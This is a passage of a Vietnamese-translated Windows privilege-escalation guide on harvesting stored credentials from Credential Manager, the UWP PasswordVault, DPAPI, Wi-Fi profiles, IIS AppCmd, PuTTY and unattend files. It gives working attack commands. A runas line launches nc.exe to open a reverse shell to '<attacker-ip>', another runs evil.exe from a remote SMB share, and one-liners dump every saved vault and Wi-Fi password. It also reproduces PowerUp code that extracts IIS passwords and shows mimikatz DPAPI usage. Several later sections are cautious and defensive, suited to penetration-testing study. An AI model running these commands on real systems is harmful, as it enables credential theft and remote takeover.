Hãy xem `DefaultUserName` và `DefaultDomainName` là thông tin ngữ cảnh tài khoản, không phải thông tin xác thực. Giá trị `DefaultPassword` hoặc `AltDefaultPassword` không rỗng là một phát hiện về mật khẩu dạng văn bản thuần trong Registry. Nếu `AutoAdminLogon=1` nhưng không đọc được mật khẩu dạng văn bản thuần, thì đó chỉ là một manh mối: [Sysinternals Autologon có thể lưu mật khẩu dưới dạng bí mật LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), và việc đọc Registry thông thường không xác định được bí mật đó có tồn tại hoặc có thể truy xuất hay không. Hãy kiểm tra quyền truy cập và cấu hình đăng nhập thực tế trước khi báo cáo việc lộ thông tin xác thực.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Trình quản lý thông tin xác thực / Kho Windows

Từ [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Kho Windows lưu trữ thông tin xác thực người dùng cho máy chủ, trang web và các chương trình khác mà **Windows** có thể dùng để **tự động đăng nhập cho người dùng**. Thoạt đầu, điều này có thể khiến bạn nghĩ rằng người dùng có thể lưu thông tin xác thực cho các trang như Facebook, Twitter hoặc Gmail để trình duyệt tự động đăng nhập, nhưng thực tế không phải vậy.

Kho Windows lưu trữ thông tin xác thực mà Windows có thể dùng để tự động đăng nhập cho người dùng, nghĩa là bất kỳ **ứng dụng Windows nào cần thông tin xác thực để truy cập một tài nguyên** (máy chủ hoặc trang web) **đều có thể sử dụng Trình quản lý thông tin xác thực** này và Kho Windows, rồi dùng thông tin xác thực đã cung cấp thay vì lúc nào người dùng cũng phải nhập tên người dùng và mật khẩu.

Trừ khi các ứng dụng tương tác với Trình quản lý thông tin xác thực, tôi không nghĩ chúng có thể sử dụng thông tin xác thực cho một tài nguyên nhất định. Vì vậy, nếu ứng dụng của bạn muốn sử dụng kho lưu trữ, bằng cách nào đó ứng dụng cần **giao tiếp với trình quản lý thông tin xác thực và yêu cầu thông tin xác thực cho tài nguyên đó** từ kho lưu trữ mặc định.

Dùng `cmdkey` để liệt kê thông tin xác thực đã lưu trên máy.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Sau đó, bạn có thể dùng `runas` với tùy chọn `/savecred` để sử dụng thông tin xác thực đã lưu. Ví dụ sau gọi một tệp nhị phân từ xa thông qua một chia sẻ SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Dùng `runas` với một bộ thông tin xác thực được cung cấp.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Lưu ý rằng mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), hoặc từ [mô-đun Empire Powershells](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>PasswordVault của UWP / Kho thông tin xác thực

Các ứng dụng UWP hiện đại của Windows, Microsoft Edge và các dịch vụ hệ thống hiện đại lưu trữ mã thông báo xác thực và mật khẩu dạng văn bản thuần trong `PasswordVault` của Universal Windows Platform (UWP) (cũng được hiển thị dưới dạng `Web Credentials` trong `vaultcmd`). Kho lưu trữ này được cô lập theo phiên và có thể giải mã bằng cơ chế tích hợp mà không cần quyền quản trị hoặc quyền `SeDebugPrivilege`.

Thực thi lệnh PowerShell này trong phiên đang hoạt động của người dùng để trích xuất và giải mã ngay lập tức tất cả tên người dùng và mật khẩu dạng văn bản thuần đã lưu:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Data Protection API (DPAPI)** cung cấp phương thức mã hóa dữ liệu đối xứng, chủ yếu được sử dụng trong hệ điều hành Windows để mã hóa đối xứng các khóa riêng bất đối xứng. Cơ chế mã hóa này tận dụng bí mật của người dùng hoặc hệ thống để góp phần đáng kể vào độ hỗn loạn.

**DPAPI cho phép mã hóa khóa bằng khóa đối xứng được suy ra từ thông tin bí mật đăng nhập của người dùng**. Trong các tình huống mã hóa hệ thống, cơ chế này sử dụng thông tin bí mật xác thực miền của hệ thống.

Các khóa RSA của người dùng đã mã hóa bằng DPAPI được lưu trong thư mục `%APPDATA%\Microsoft\Protect\{SID}`, trong đó `{SID}` là [mã định danh bảo mật](https://en.wikipedia.org/wiki/Security_Identifier) của người dùng. **Khóa DPAPI, nằm cùng tệp với khóa chính bảo vệ các khóa riêng của người dùng**, thường gồm 64 byte dữ liệu ngẫu nhiên. (Lưu ý rằng quyền truy cập vào thư mục này bị hạn chế, khiến không thể liệt kê nội dung thư mục bằng lệnh `dir` trong CMD, dù có thể liệt kê bằng PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Bạn có thể dùng **mô-đun mimikatz** `dpapi::masterkey` cùng các đối số thích hợp (`/pvk` hoặc `/rpc`) để giải mã khóa.

Các **tệp thông tin xác thực được bảo vệ bằng mật khẩu chính** thường nằm ở:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Bạn có thể dùng **mô-đun mimikatz** `dpapi::cred` cùng `/masterkey` thích hợp để giải mã.\
Bạn có thể **trích xuất nhiều khóa chính** **DPAPI** từ **bộ nhớ** bằng mô-đun `sekurlsa::dpapi` (nếu bạn có quyền root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Thông tin xác thực PowerShell

**Thông tin xác thực PowerShell** thường được dùng cho **tập lệnh** và các tác vụ tự động hóa như một cách thuận tiện để lưu thông tin xác thực đã mã hóa. Thông tin xác thực được bảo vệ bằng **DPAPI**, điều này thường có nghĩa là chỉ cùng người dùng trên cùng máy tính đã tạo chúng mới có thể giải mã.

Tệp thông tin xác thực đã xuất có thể mang tên tệp hoặc đường dẫn `.xml` tùy ý. Khi tập lệnh hoặc danh mục tệp trỏ đến một tệp, hãy xác định thư mục hồ sơ thực tế của tài khoản thay vì mặc định là `C:\Users`: [Windows có thể đặt hồ sơ ở nơi khác](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Tệp có thể đọc được chỉ là manh mối; [`Export-Clixml` của Windows liên kết thông tin xác thực đã mã hóa với người dùng và máy tính thực hiện thao tác xuất](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), và mọi tài khoản khôi phục được cũng phải có quyền hợp lệ riêng trên dịch vụ dự định sử dụng. Trước tiên, hãy kiểm tra đường dẫn và ACL, không in các giá trị đã mã hóa hoặc dạng văn bản thuần trong quá trình liệt kê thông thường.

Để **giải mã** thông tin xác thực PS từ tệp chứa chúng, bạn có thể thực hiện như sau:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Các kết nối RDP đã lưu

Bạn có thể tìm thấy chúng tại `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
và trong `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Các lệnh đã chạy gần đây

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Trình quản lý thông tin xác thực Remote Desktop**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Dùng mô-đun `dpapi::rdg` của **Mimikatz** cùng với `/masterkey` phù hợp để **giải mã mọi tệp .rdg**\
Bạn có thể **trích xuất nhiều khóa chính DPAPI** từ bộ nhớ bằng mô-đun `sekurlsa::dpapi` của Mimikatz

**mRemoteNG sử dụng một kho lưu trữ kết nối khác.** Kiểm tra các tệp XML có thể đọc được trong `%APPDATA%\mRemoteNG` và thư mục Documents của người dùng, bao gồm cả các tệp có tên thông thường như `config.xml`. Xác định lược đồ kết nối và các thuộc tính `Password` được mã hóa trước khi xem một tệp XML là manh mối về thông tin xác thực. Giá trị được lưu không phải là mật khẩu DPAPI/RDCMan; khả năng khôi phục phụ thuộc vào cài đặt mã hóa của tệp và việc có sử dụng mật khẩu chính tùy chỉnh hay không. Tránh in các giá trị đã mã hóa khi liệt kê trên diện rộng.

**Các bản xuất hồ sơ Remote Desktop Plus** cũng có thể đọc được trong thư mục người dùng hoặc thư mục quản trị dùng chung. Bản xuất `profiles.xml` cũ có các mục `Data/Profile` với các phần tử `ProfileName`, `Password` và `Secure`. Hãy xem phần tử mật khẩu không rỗng là manh mối về thông tin xác thực, nhưng không in giá trị đó hoặc mặc định rằng đó là văn bản thuần: [ghi chú của nhà cung cấp](https://www.donkz.nl/) cho biết cơ chế bảo vệ hồ sơ có thể được liên kết với tài khoản và máy tính tạo hồ sơ, hoặc được cấu hình với mức bảo vệ thấp hơn. Xác nhận nguồn gốc của tệp và các điều kiện khôi phục trước khi dựa vào tệp đó.

### <span class="translation-source-anchor" id="sticky-notes"></span>Ghi chú dán

Mọi người thường dùng ứng dụng Sticky Notes trên máy trạm Windows để **lưu mật khẩu** và thông tin khác mà không nhận ra đây là một tệp cơ sở dữ liệu. Tệp này nằm tại `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` và luôn đáng để tìm kiếm, kiểm tra.

Đôi khi mọi người lưu mật khẩu và thông tin khác trong các ứng dụng ghi chú dạng giấy nhớ. Ứng dụng Sticky Notes được đóng gói của Microsoft thường lưu ghi chú tại `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; các ứng dụng cũ hơn hoặc khác có thể dùng những kho lưu trữ hồ sơ người dùng khác, bao gồm LevelDB. Hãy xác định ứng dụng đã cài đặt và định dạng lưu trữ trước khi xem việc không tìm thấy tệp SQLite là bằng chứng không có ghi chú.

Nếu Sticky Notes đang dùng nhật ký ghi trước SQLite, chỉ sao chép `plum.sqlite` có thể bỏ sót các ghi chú gần đây đã được xác nhận. Giữ `plum.sqlite-wal` tương ứng cùng với một bản sao cơ sở dữ liệu nhất quán, đồng thời đưa vào `plum.sqlite-shm` nếu có; chỉ mục bộ nhớ dùng chung có thể được dựng lại, nhưng WAL là một phần trong trạng thái bền vững của cơ sở dữ liệu. Xem [tài liệu về WAL của SQLite](https://www.sqlite.org/wal.html). Ghi chú có chứa tên tài khoản hoặc mật khẩu chỉ là manh mối về thông tin xác thực: hãy xác minh riêng tài khoản, quyền truy cập được phép và việc tái sử dụng mật khẩu. Bản ghi được mã hóa trong trình quản lý mật khẩu còn cần khóa giải mã thực tế và cách diễn giải riêng của ứng dụng trước khi có thể xác nhận một lần đăng nhập với đặc quyền cao hơn.

### AppCmd.exe

**Lưu ý rằng để khôi phục mật khẩu từ AppCmd.exe, bạn cần có quyền Quản trị viên và chạy ở mức Toàn vẹn cao.**\
**AppCmd.exe** nằm trong thư mục `%systemroot%\system32\inetsrv\`.\
Nếu tệp này tồn tại thì có thể một số **thông tin xác thực** đã được cấu hình và có thể **khôi phục**.

Mã này được trích xuất từ [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Kiểm tra xem `C:\Windows\CCM\SCClient.exe` có tồn tại không.\
Trình cài đặt được **chạy với quyền SYSTEM**, nhiều trình cài đặt dễ bị **DLL Sideloading (Thông tin từ** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Tệp và Registry (Thông tin xác thực)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Dấu vết thông tin xác thực trong Registry của công cụ hỗ trợ

Một số bản cài đặt công cụ hỗ trợ từ xa cũ giữ lại các tên giá trị liên quan đến mật khẩu trong những khóa Registry cố định của ứng dụng. Ví dụ, theo [giải thích của nhà cung cấp về khóa Registry](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), `SecurityPasswordAES` của TeamViewer cho biết có mật khẩu phiên tĩnh được cấu hình trong các phiên bản trước phiên bản 9. Dấu hiệu trong tên giá trị chỉ là manh mối để rà soát: hãy xác minh phiên bản đã cài đặt, dữ liệu giá trị có thể đọc được, định dạng và cách xác thực hiện tại trước khi đánh giá thông tin xác thực đó. Để chuyển từ mật khẩu hỗ trợ từ xa sang một tài khoản Windows có đặc quyền cao hơn, còn cần xác nhận mật khẩu thực sự được tái sử dụng và tài khoản đó được phép truy cập. Không đưa văn bản mật mã và mật khẩu đã khôi phục vào kết quả liệt kê thông thường.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Bảng tính dùng chung có trang tính được bảo vệ

Nếu nghi ngờ sổ làm việc dùng chung có thể đọc được chứa dữ liệu tài khoản, hãy phân biệt **mã hóa tệp** với tính năng bảo vệ trang tính hoặc cột bị ẩn. [Microsoft cho biết](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) rằng tính năng bảo vệ trang tính kiểm soát việc chỉnh sửa và không phải là tính năng bảo mật; chỉ riêng tính năng này không chứng minh nội dung sổ làm việc đã được mã hóa. Chỉ xem xét những tệp có liên quan và được phép truy cập, đồng thời tránh in các bí mật có thể có trong quá trình liệt kê trên diện rộng. Chỉ riêng đường dẫn `.xlsx` có thể đọc được, trang tính được bảo vệ hoặc cột bị ẩn không chứng minh rằng có thông tin xác thực hay tài khoản nào có đặc quyền cao hơn; hãy xác minh riêng dữ liệu thực tế và quyền hiện tại của tài khoản.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Các bản vá thay đổi được lưu giữ trên máy chủ CI

Máy chủ CI có thể giữ lại các thay đổi mã nguồn đã gửi trong thư mục dữ liệu ngay cả khi quá trình dựng đã hoàn tất. [Tài liệu của TeamCity ghi](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` là nơi lưu trữ các thay đổi từ lần chạy từ xa; thư mục dữ liệu có thể được cấu hình và không nhất thiết nằm trong `ProgramData`. Một bản vá dễ đọc có thể giữ lại các tham chiếu bị xóa hoặc được thêm vào tệp thông tin xác thực, khóa mã hóa hoặc tập lệnh sử dụng cả hai. Ví dụ: quy trình PowerShell `ConvertTo-SecureString -Key` cần cả khóa AES lẫn chuỗi đã mã hóa; [Tài liệu của Microsoft](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) cho biết khóa được cung cấp riêng. Trước tiên, chỉ xem xét tên các bản vá có thể truy cập, sau đó kiểm tra nội dung liên quan theo đúng quyền hạn mà không in bí mật trong đầu ra liệt kê thông thường. Chỉ riêng đường dẫn bản vá, giá trị đã mã hóa hoặc tham chiếu khóa không chứng minh được rằng thông tin xác thực hợp lệ hay có quyền truy cập cao hơn. Giới hạn ACL của thư mục dữ liệu và tránh đưa bí mật vào các thay đổi bản dựng.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Xoay vòng mật khẩu quản trị viên cục bộ tùy chỉnh

Một công cụ tự viết để xoay vòng mật khẩu có thể lưu mật khẩu quản trị viên cục bộ đã mã hóa trong một dịch vụ cục bộ, đồng thời giữ thông tin xác thực của kho dữ liệu trong tệp `.env` có thể đọc được hoặc bên cạnh tệp nhị phân trình cập nhật. Hãy xem xét cùng lúc tác vụ đã lên lịch, tài khoản, ACL cấu hình, trình lắng nghe và quyền của kho dữ liệu của trình cập nhật. Ngay cả kho dữ liệu chỉ liên kết với giao diện loopback vẫn có thể được người dùng cục bộ có thông tin xác thực hợp lệ truy cập, nhưng chỉ riêng việc xác thực không chứng minh được quyền đọc các bản ghi liên quan. Nếu có thể truy cập hạt giống mã hóa hoặc vật liệu khóa ở cùng nơi với bản mã, hãy xem xét chính xác cách dẫn xuất khóa trước khi tin cậy vào phương thức mã hóa. Một phương thức xác định khóa AES từ hạt giống bị lộ bằng [`math/rand`](https://pkg.go.dev/math/rand) của Go không phù hợp để bảo vệ mật khẩu đó; Go ghi rõ gói này không thích hợp cho tính ngẫu nhiên nhạy cảm về bảo mật. Hãy xác nhận mọi mật khẩu khôi phục được vẫn còn hiệu lực và thuộc về tài khoản trong nhóm Quản trị viên cục bộ trước khi xem đó là một con đường leo thang đặc quyền. Chỉ riêng tác vụ đã lên lịch, đường dẫn `.env` hoặc khối dữ liệu đã mã hóa không chứng minh được bất kỳ điều kiện nào trong số đó. Không đưa mật khẩu và vật liệu khóa vào đầu ra liệt kê thông thường.

Sử dụng [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) để quản lý mật khẩu quản trị viên cục bộ. Các biện pháp kiểm soát truy cập và nơi lưu trữ dựa trên thư mục hoặc Entra của hệ thống này khác với kho dữ liệu cục bộ tùy chỉnh; [Các vai trò Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) cũng quyết định liệu người dùng kho dữ liệu đã xác thực có thể đọc một chỉ mục cụ thể hay không.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Tệp lưu trữ plugin máy chủ Java và việc tái sử dụng thông tin xác thực

Một số plugin máy chủ Java được phân phối dưới dạng tệp lưu trữ JAR trong thư mục `plugins` của máy chủ. Một plugin tùy chỉnh có thể đọc được có thể chứa cấu hình hoặc mã byte với thông tin xác thực dịch vụ được nhúng. Chỉ xem xét tệp lưu trữ khi được phép và không đưa bí mật khôi phục được vào đầu ra liệt kê thông thường. Chỉ riêng đường dẫn plugin không chứng minh được rằng có bí mật; mật khẩu dịch vụ khôi phục được chỉ giúp có quyền cao hơn nếu mật khẩu đó cũng hợp lệ cho một tài khoản có đặc quyền cao hơn. Kiểm tra ACL của các tệp liên quan và thay thông tin xác thực được tái sử dụng bằng các bí mật riêng biệt. Xem [hướng dẫn cài đặt plugin của PaperMC](https://docs.papermc.io/paper/adding-plugins/) để biết bố cục thư mục và [tài liệu JAR của Oracle](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) để biết nội dung của tệp lưu trữ.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Thông tin xác thực cơ sở dữ liệu nhúng của Openfire

Bản cài đặt Openfire sử dụng cơ sở dữ liệu nhúng có thể lưu `openfire.script` trong `Openfire\embedded-db`. Nếu tài khoản hiện tại có thể đọc tệp này, hãy xem xét đồng thời các bản ghi `OFUSER` và thuộc tính `passwordKey`. [Tài liệu về nhà cung cấp người dùng](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) của Openfire cho biết mật khẩu có thể được lưu dưới dạng văn bản thuần hoặc được mã hóa bằng khóa lưu trong thuộc tính đó. Mật khẩu khôi phục được chỉ có ý nghĩa đối với việc leo thang đặc quyền nếu nó vẫn hợp lệ cho một danh tính có đặc quyền cao hơn; chỉ riêng tên tệp không chứng minh được quyền đọc hay việc tái sử dụng thông tin xác thực. Đường dẫn này là manh mối để kiểm kê, vì vậy không đưa nội dung cơ sở dữ liệu và thông tin xác thực vào kết quả liệt kê thông thường.

Tệp riêng biệt `Openfire\conf\openfire.xml` có thể tiết lộ các cổng được cấu hình và giao diện liên kết của bảng điều khiển quản trị, ngay cả khi đang dùng cơ sở dữ liệu bên ngoài. Openfire thường liên kết bảng điều khiển quản trị với giao diện loopback; điều đó vẫn cho phép tài khoản cục bộ truy cập địa chỉ này nếu trình lắng nghe đang chạy. Hãy kiểm tra đồng thời trình lắng nghe thực tế, vai trò quản trị được cấp phép, chính sách tải plugin lên và danh tính dịch vụ Openfire. Quản trị viên có thể cài plugin cũng có thể khiến mã của plugin chạy trong ngữ cảnh của dịch vụ; mức đặc quyền có thể rất cao nếu dịch vụ chạy dưới quyền LocalSystem. Mật khẩu tài khoản trùng khớp hoặc đường dẫn cấu hình có thể đọc được, khi đứng riêng lẻ, không chứng minh được quyền truy cập bảng điều khiển quản trị hay khả năng thực thi mã. Xem [hướng dẫn cài đặt và quản lý plugin](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) của nhà cung cấp và [thuộc tính API tải plugin lên](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Cấu hình máy chủ quản lý phục vụ điều tra pháp chứng

Các cấu hình máy chủ Velociraptor, thường có tên `server.config.yaml`, có thể chứa `CA.private_key` của CA nội bộ. Nếu người dùng có ít đặc quyền hơn có thể đọc khóa này, họ có thể tạo chứng chỉ máy khách API. Việc này có dẫn đến đặc quyền cao hơn hay không phụ thuộc vào vai trò người dùng trên máy chủ, khả năng truy cập API và danh tính mà máy chủ hoặc tác nhân đích chạy dưới quyền đó. Cấu hình máy khách chứa dữ liệu khác; tìm thấy cấu hình này không chứng minh được quyền truy cập CA của máy chủ. Một số hệ thống triển khai lưu khóa riêng của CA ngoại tuyến, vì vậy tệp cấu hình máy chủ có thể đọc được cũng có thể không chứa khóa ký.

Trên máy chủ Windows, hãy kiểm tra ACL của cấu hình **máy chủ** trong thư mục cài đặt và mọi bản sao lưu được bảo vệ. Một vị trí có thể có là `%ProgramFiles%\VelociraptorServer\server.config.yaml`; nếu đường dẫn được cấu hình cho dịch vụ khác với đường dẫn này, hãy dùng đường dẫn của dịch vụ. Xác nhận danh tính hiện tại có thể đọc tệp và `CA.private_key` thực sự hiện diện. Tránh in khóa riêng vào nhật ký hoặc kết quả liệt kê. Quy trình `config api_client` của nhà cung cấp dùng khóa CA để cấp chứng chỉ máy khách, nhưng cũng cần có vai trò hiệu lực phía máy chủ; việc tạo hoặc thay đổi vai trò có thể đòi hỏi quyền ghi vào kho dữ liệu hoặc khởi động lại. Một danh tính máy chủ có đặc quyền sẵn có có thể tạo ra một con đường khác ngay cả khi không thể thực hiện các thao tác ghi đó. Các truy vấn API có quyền thực thi chạy trong ngữ cảnh máy chủ hoặc tác nhân liên quan, vốn có thể được cấp đặc quyền rất cao.

Bảo vệ cấu hình và bản sao lưu của máy chủ bằng ACL nghiêm ngặt, giữ khóa ký CA ngoại tuyến nếu có thể, đồng thời hạn chế vai trò API và quyền truy cập trình lắng nghe. Xem [tài liệu API của Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) và [hướng dẫn cấu hình bảo mật](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Thông tin xác thực Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY là một trình quản lý phiên riêng biệt. Kho lưu trữ được mã hóa gốc có thể nằm tại `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, trong khi bản sao lưu phiên được xuất có thể mang tên `sessions-backup.dat` và được lưu ở nơi khác. [Hướng dẫn xuất dữ liệu của SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) cho biết các tệp xuất được mã hóa bằng mật khẩu và có thể chứa phiên, khóa, tập lệnh, thẻ và mối liên kết; [diễn đàn hỗ trợ](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) của họ xác định vị trí kho lưu trữ gốc. Trước tiên, hãy kiểm tra quyền và đường dẫn tệp. Việc tìm thấy một trong hai tệp không tiết lộ mật khẩu, cũng không chứng minh rằng bất kỳ thông tin xác thực nào đã lưu vẫn còn hợp lệ hoặc có đặc quyền cao hơn.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Khóa máy chủ SSH của Putty

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Khóa SSH trong registry

Khóa riêng SSH có thể được lưu trong khóa registry `HKCU\Software\OpenSSH\Agent\Keys`, vì vậy bạn nên kiểm tra xem ở đó có gì đáng chú ý không:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Nếu tìm thấy mục nào trong đường dẫn đó thì nhiều khả năng đó là khóa SSH đã lưu. Khóa được lưu ở dạng mã hóa nhưng có thể dễ dàng giải mã bằng [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Xem thêm thông tin về kỹ thuật này tại đây: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Nếu dịch vụ `ssh-agent` chưa chạy và bạn muốn dịch vụ tự khởi động khi bật máy, hãy chạy:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Có vẻ như kỹ thuật này không còn hiệu lực. Tôi đã thử tạo một số khóa ssh, thêm chúng bằng `ssh-add` rồi đăng nhập qua ssh vào một máy. Registry HKCU\Software\OpenSSH\Agent\Keys không tồn tại và procmon không phát hiện việc sử dụng `dpapi.dll` trong quá trình xác thực khóa bất đối xứng.

### <span class="translation-source-anchor" id="unattended-files"></span>Tệp cài đặt tự động

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
